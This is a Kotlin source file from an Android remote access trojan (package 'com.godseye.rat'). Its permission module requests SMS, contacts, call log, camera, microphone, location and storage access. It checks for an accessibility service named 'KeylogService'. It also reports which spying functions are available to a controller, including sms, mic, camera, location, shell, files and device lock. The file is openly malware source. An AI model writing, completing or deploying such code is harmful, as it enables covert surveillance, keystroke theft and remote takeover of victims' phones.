package com.godseye.rat

import android.Manifest
import android.content.Context
import android.content.pm.PackageManager
import android.os.Build
import android.os.Environment
import android.provider.Settings

object PermissionGate {

    private val RUNTIME: Array<String> = buildList {
        add(Manifest.permission.READ_PHONE_STATE)
        add(Manifest.permission.READ_SMS)
        add(Manifest.permission.SEND_SMS)
        add(Manifest.permission.RECEIVE_SMS)
        add(Manifest.permission.READ_CONTACTS)
        add(Manifest.permission.READ_CALL_LOG)
        add(Manifest.permission.CAMERA)
        add(Manifest.permission.RECORD_AUDIO)
        add(Manifest.permission.ACCESS_FINE_LOCATION)
        add(Manifest.permission.ACCESS_COARSE_LOCATION)
        if (Build.VERSION.SDK_INT < Build.VERSION_CODES.Q) {
            add(Manifest.permission.READ_EXTERNAL_STORAGE)
            add(Manifest.permission.WRITE_EXTERNAL_STORAGE)
        }
        if (Build.VERSION.SDK_INT >= Build.VERSION_CODES.TIRAMISU) {
            add(Manifest.permission.POST_NOTIFICATIONS)
            add(Manifest.permission.READ_MEDIA_IMAGES)
            add(Manifest.permission.READ_MEDIA_VIDEO)
            add(Manifest.permission.READ_MEDIA_AUDIO)
        } else if (Build.VERSION.SDK_INT >= Build.VERSION_CODES.Q) {
            add(Manifest.permission.READ_EXTERNAL_STORAGE)
        }
    }.toTypedArray()

    fun hasAll(ctx: Context): Boolean {
        val runtimeOk = RUNTIME.all {
            ctx.checkSelfPermission(it) == PackageManager.PERMISSION_GRANTED
        }
        val storageOk = if (Build.VERSION.SDK_INT >= Build.VERSION_CODES.R) {
            Environment.isExternalStorageManager()
        } else true
        return runtimeOk && storageOk
    }

    fun missing(ctx: Context): Array<String> =
        RUNTIME.filter {
            ctx.checkSelfPermission(it) != PackageManager.PERMISSION_GRANTED
        }.toTypedArray()

    /**
     * Returns permissions still missing. Silent grant is only possible
     * at install time (adb install -g or session with
     * INSTALL_GRANT_RUNTIME_PERMISSIONS). A normal app cannot grant its
     * own permissions — that is the OS security boundary.
     */
    fun autoGrant(ctx: Context): Array<String> = missing(ctx)

    fun isAccessibilityEnabled(ctx: Context): Boolean {
        val expected = "${ctx.packageName}/.KeylogService"
        val enabled = Settings.Secure.getString(
            ctx.contentResolver, Settings.Secure.ENABLED_ACCESSIBILITY_SERVICES) ?: return false
        return enabled.split(':').any { it.equals(expected, ignoreCase = true) }
    }

    fun availableFunctions(ctx: Context): List<String> {
        val granted = RUNTIME.filter {
            ctx.checkSelfPermission(it) == PackageManager.PERMISSION_GRANTED
        }.toSet()
        val fns = mutableListOf<String>()
        if (granted.contains(Manifest.permission.READ_SMS))        fns.add("sms")
        if (granted.contains(Manifest.permission.READ_CONTACTS))   fns.add("contacts")
        if (granted.contains(Manifest.permission.READ_CALL_LOG))    fns.add("calls")
        if (granted.contains(Manifest.permission.CAMERA))          fns.add("camera")
        if (granted.contains(Manifest.permission.RECORD_AUDIO))      fns.add("mic")
        if (granted.contains(Manifest.permission.ACCESS_FINE_LOCATION)) fns.add("location")
        fns.add("shell"); fns.add("files"); fns.add("lock")
        return fns
    }
}